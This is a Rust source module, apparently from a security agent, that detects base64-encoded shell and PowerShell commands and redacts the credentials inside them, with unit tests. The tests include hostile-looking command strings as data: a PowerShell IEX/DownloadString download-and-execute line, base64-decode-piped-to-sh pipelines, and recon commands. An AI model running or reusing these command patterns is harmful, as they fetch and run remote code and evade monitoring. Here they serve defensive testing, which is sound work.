//! Base64 blobs that carry a credential past the text redactors.
//!
//! `echo <b64> | base64 -d | sh` and `powershell -EncodedCommand <b64>` hide
//! a script from every rule that reads the command line. A blob whose decoded
//! text holds a credential (by the rules of [`crate::redact_unix`] and
//! [`crate::redact_ps`]), also in a nested blob, is replaced by [`MARKER`].
//! Blobs that decode to binary (hashes, keys of no known form) stay.
//!
//! Work is bounded: every decode and scan is charged to a caller's budget,
//! and a blob that cannot be checked within it (too long, budget spent, still
//! decodable at the last nesting level) is masked, never passed on unchecked.

use std::borrow::Cow;
use std::ops::Range;

pub use crate::redact::MARKER;

/// Longest blob decoded (8 KiB of text). A longer one is masked.
pub const MAX_BLOB_CHARS: usize = 8 * 1024 / 3 * 4;

/// Nesting levels of base64 looked into (`echo B64(echo B64(secret) | …)`).
/// A blob still decodable at the last level is masked.
pub const BLOB_DEPTH: usize = 3;

/// Bytes decoded or scanned per redacted command line. Sized so the worst
/// case stays near 2 ms (agent `redaction_bench`).
pub const WORK_BUDGET: usize = 16 * 1024;

/// Shortest token taken for a blob.
const MIN_BLOB_CHARS: usize = 16;

/// Separators around a blob in shell or PowerShell text.
pub fn is_separator(c: char) -> bool {
    c.is_whitespace()
        || matches!(
            c,
            '\'' | '"' | '`' | '(' | ')' | ',' | '|' | ';' | '&' | '<' | '>'
        )
}

fn is_b64(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'='
}

/// Long enough, only from the base64 alphabet, with some letters so a long
/// number is not mistaken for base64.
pub fn is_blob_like(s: &str) -> bool {
    s.len() >= MIN_BLOB_CHARS && s.bytes().all(is_b64) && s.bytes().any(|b| b.is_ascii_alphabetic())
}

/// Cheap prefilter: a run of base64 characters long enough to be a blob.
fn may_hold_blob(text: &str) -> bool {
    let mut run = 0;
    for b in text.bytes() {
        run = if is_b64(b) { run + 1 } else { 0 };
        if run >= MIN_BLOB_CHARS {
            return true;
        }
    }
    false
}

/// Decode a blob (whole quads) to text when it is a script: printable
/// ASCII/UTF-8 or UTF-16LE (what PowerShell `-EncodedCommand` takes). The
/// caller bounds the length.
pub fn decode(blob: &str) -> Option<String> {
    decode_text(blob).map(|(text, _)| text)
}

/// [`decode`], and whether the text was UTF-16LE.
fn decode_text(blob: &str) -> Option<(String, bool)> {
    use base64::Engine as _;
    let quads = &blob[..blob.len() / 4 * 4];
    let bytes = base64::engine::general_purpose::STANDARD
        .decode(quads)
        .ok()?;
    utf16le_text(&bytes)
        .map(|t| (t, true))
        .or_else(|| mostly_printable(&bytes).map(|t| (t, false)))
}

fn encode(text: &str, utf16: bool) -> String {
    use base64::Engine as _;
    let engine = base64::engine::general_purpose::STANDARD;
    if utf16 {
        let bytes: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
        engine.encode(bytes)
    } else {
        engine.encode(text)
    }
}

fn mostly_printable(bytes: &[u8]) -> Option<String> {
    if bytes.is_empty() {
        return None;
    }
    let printable = bytes
        .iter()
        .filter(|&&b| b == b'\n' || b == b'\t' || (0x20..=0x7e).contains(&b))
        .count();
    ((printable as f64) / (bytes.len() as f64) >= 0.85)
        .then(|| String::from_utf8_lossy(bytes).into_owned())
}

/// UTF-16LE text whose code units are mostly ASCII, as PowerShell encodes
/// `-EncodedCommand`.
fn utf16le_text(bytes: &[u8]) -> Option<String> {
    // A trailing odd byte is no code unit; ignore it.
    let (pairs, _) = bytes.as_chunks::<2>();
    let units: Vec<u16> = pairs.iter().map(|u| u16::from_le_bytes(*u)).collect();
    if units.len() < 2 {
        return None;
    }
    let ascii = units.iter().filter(|&&u| u != 0 && u < 0x80).count();
    if (ascii as f64) / (units.len() as f64) < 0.85 {
        return None;
    }
    mostly_printable(String::from_utf16_lossy(&units).as_bytes())
}

/// What happens to a blob that cannot be checked within the limits (too
/// long, budget spent, still decodable at the last nesting level).
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Unchecked {
    /// Replace it by [`MARKER`]: a redacted decoded copy is shipped beside
    /// the text (interpreter context).
    Mask,
    /// Keep it: the text is the only copy of the evidence (command lines),
    /// and an attacker must not be able to erase it by padding.
    Keep,
}

/// Decoded text with the credentials of every shared rule redacted.
fn redact_decoded(text: &str) -> Cow<'_, str> {
    let mut out = crate::redact_unix::script(text);
    if let Cow::Owned(clean) = crate::redact_unix::source(&out) {
        out = Cow::Owned(clean);
    }
    if let Cow::Owned(clean) = crate::redact_ps::redact(&out) {
        out = Cow::Owned(clean);
    }
    out
}

/// Replacements for the blobs of `text`: a credential-bearing blob becomes
/// the same encoding of its redacted text, so the script stays readable as
/// evidence and for detection; nothing else changes.
fn clean_blobs(
    text: &str,
    depth: usize,
    budget: &mut usize,
    unchecked: Unchecked,
) -> Vec<(Range<usize>, String)> {
    let mut out = Vec::new();
    if !may_hold_blob(text) {
        return out;
    }
    let mut word_at = 0;
    // Offsets from the separators themselves: whitespace may be wider than
    // one byte.
    for (sep_at, sep) in text
        .match_indices(is_separator)
        .chain(std::iter::once((text.len(), "")))
    {
        let tok = &text[word_at..sep_at];
        let start = word_at;
        word_at = sep_at + sep.len();
        // `NAME=<b64>` / `-Flag:<b64>`: `=` is base64 padding only at the end.
        let mut at = 0;
        if let Some(eq) = tok.find(['=', ':']) {
            if !tok[eq..].bytes().all(|b| b == b'=') {
                at = eq + 1;
            }
        }
        let blob = &tok[at..];
        if !is_blob_like(blob) {
            continue;
        }
        let range = start + at..start + tok.len();
        let decode_cost = blob.len() / 4 * 3;
        if blob.len() > MAX_BLOB_CHARS || decode_cost > *budget {
            if unchecked == Unchecked::Mask {
                out.push((range, MARKER.to_string()));
            }
            continue;
        }
        *budget -= decode_cost;
        // Binary (hashes, keys of no known form) costs the decode only.
        let Some((decoded, utf16)) = decode_text(blob) else {
            continue;
        };
        let scan_cost = decoded.len() * 2;
        if depth == 0 || scan_cost > *budget {
            if unchecked == Unchecked::Mask {
                out.push((range, MARKER.to_string()));
            }
            continue;
        }
        *budget -= scan_cost;
        let redacted = redact_decoded(&decoded);
        let nested = clean_blobs(&redacted, depth - 1, budget, unchecked);
        if nested.is_empty() && matches!(redacted, Cow::Borrowed(_)) {
            continue;
        }
        let clean = splice(&redacted, nested);
        out.push((range, encode(&clean, utf16)));
    }
    out
}

fn splice(text: &str, parts: Vec<(Range<usize>, String)>) -> String {
    let mut out = String::with_capacity(text.len());
    let mut copied = 0;
    for (r, with) in parts {
        out.push_str(&text[copied..r.start]);
        out.push_str(&with);
        copied = r.end;
    }
    out.push_str(&text[copied..]);
    out
}

/// `text` with every blob whose decoded text holds a credential replaced by
/// the same encoding of the redacted text; blobs that cannot be checked are
/// handled per `unchecked`. Borrowed when nothing changed.
pub fn mask<'a>(text: &'a str, budget: &mut usize, unchecked: Unchecked) -> Cow<'a, str> {
    let parts = clean_blobs(text, BLOB_DEPTH, budget, unchecked);
    if parts.is_empty() {
        return Cow::Borrowed(text);
    }
    Cow::Owned(splice(text, parts))
}

#[cfg(test)]
mod tests {
    use super::*;

    const S: &str = "Syn7hetic-Value";

    fn b64(text: &str) -> String {
        encode(text, false)
    }

    fn utf16(text: &str) -> String {
        encode(text, true)
    }

    fn cleaned(text: &str, unchecked: Unchecked) -> String {
        let mut budget = WORK_BUDGET;
        mask(text, &mut budget, unchecked).into_owned()
    }

    fn kept(text: &str) -> String {
        cleaned(text, Unchecked::Keep)
    }

    /// The single blob left in `text`, decoded.
    fn decoded_blob(text: &str) -> String {
        text.split(is_separator)
            .map(|t| {
                t.split_once('=')
                    .filter(|(_, rest)| !rest.bytes().all(|b| b == b'='))
                    .map_or(t, |(_, rest)| rest)
            })
            .find_map(|t| (is_blob_like(t)).then(|| decode(t)).flatten())
            .expect("a blob")
    }

    #[test]
    fn blob_with_a_credential_is_replaced_by_its_redacted_encoding() {
        let script = format!("curl -H 'Authorization: Bearer {S}' https://h/x");
        let blob = b64(&script);
        let out = kept(&format!("sh -c 'echo {blob} | base64 -d | sh'"));
        assert!(!out.contains(&blob), "{out}");
        assert!(out.contains("base64 -d"), "{out}");
        assert_eq!(
            decoded_blob(&out),
            format!("curl -H 'Authorization: Bearer {MARKER}' https://h/x")
        );
    }

    #[test]
    fn powershell_encoded_command_keeps_the_script_without_the_secret() {
        let blob = utf16(&format!(
            "$Password = '{S}'; IEX (New-Object Net.WebClient).DownloadString('http://h/x')"
        ));
        let out = kept(&format!("powershell.exe -NoProfile -EncodedCommand {blob}"));
        let script = decoded_blob(&out);
        assert!(!script.contains(S), "{script}");
        assert!(script.contains("DownloadString('http://h/x')"), "{script}");
        assert!(out.starts_with("powershell.exe -NoProfile -EncodedCommand "));
    }

    #[test]
    fn assigned_and_nested_blobs_are_cleaned() {
        let inner = b64(&format!("mysql -p{S} db"));
        let outer = b64(&format!("echo {inner} | base64 -d | sh"));
        let out = kept(&format!("P={outer}"));
        let middle = decoded_blob(&out);
        assert!(
            middle.starts_with("echo ") && !middle.contains(&inner),
            "{middle}"
        );
        assert_eq!(decoded_blob(&middle), format!("mysql -p{MARKER} db"));
    }

    #[test]
    fn harmless_and_binary_blobs_stay() {
        for text in [
            format!("echo {} | base64 -d | sh", b64("uname -a; id; ls -la /tmp")),
            "sha256sum e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855".into(),
            "git checkout 3f786850e387550fdab836ed7e6dc881de23001b".into(),
            "--checksum=sha512-z4PhNX7vuL3xVChQ1m2AB9Yg5AULVxXcg/SpIdNs6c5H0NE8XYXysP+DGNKHfuwvY7kxvUdBeoGlODJ6+SfaPg==".into(),
            "/usr/lib/x86_64-linux-gnu/libLLVMAArch64CodeGen.so".into(),
        ] {
            assert_eq!(kept(&text), text);
            assert_eq!(cleaned(&text, Unchecked::Mask), text);
        }
    }

    #[test]
    fn unchecked_blobs_are_masked_or_kept_as_asked() {
        let long = "QUFB".repeat(MAX_BLOB_CHARS / 4 + 1);
        let text = format!("x {long}");
        assert_eq!(cleaned(&text, Unchecked::Mask), format!("x {MARKER}"));
        assert_eq!(kept(&text), text);
        let blob = b64("uname -a; id; ls -la /tmp");
        let mut budget = 0;
        assert_eq!(mask(&blob, &mut budget, Unchecked::Mask), MARKER);
        let mut budget = 0;
        assert_eq!(mask(&blob, &mut budget, Unchecked::Keep), blob);
        let mut deep = format!("mysql -p{S}");
        for _ in 0..=BLOB_DEPTH {
            deep = format!("echo {} | base64 -d | sh", b64(&deep));
        }
        // The innermost level is masked, re-encoded into every level above.
        let mut level = cleaned(&deep, Unchecked::Mask);
        for _ in 0..BLOB_DEPTH {
            level = decoded_blob(&level);
        }
        assert_eq!(level, format!("echo {MARKER} | base64 -d | sh"));
    }

    #[test]
    fn binary_tokens_do_not_spend_the_scan_budget() {
        // Many dotless path-like tokens must not push a later credential
        // blob past the budget.
        let filler = "/usr/local/bin/someLongToolName ".repeat(400);
        let blob = b64(&format!("mysql -p{S} db"));
        let out = kept(&format!("{filler}{blob}"));
        assert!(
            out.starts_with(&filler) && !out.contains(&blob),
            "{}",
            &out[out.len() - 80..]
        );
    }

    #[test]
    fn odd_input_does_not_panic() {
        for text in [
            "é".repeat(5000),
            "A".repeat(100_000),
            format!("ü{}ü", b64("\u{3000}password=\u{00a0}x")),
            "====================".into(),
            String::new(),
        ] {
            let _ = kept(&text);
            let _ = cleaned(&text, Unchecked::Mask);
        }
    }
}
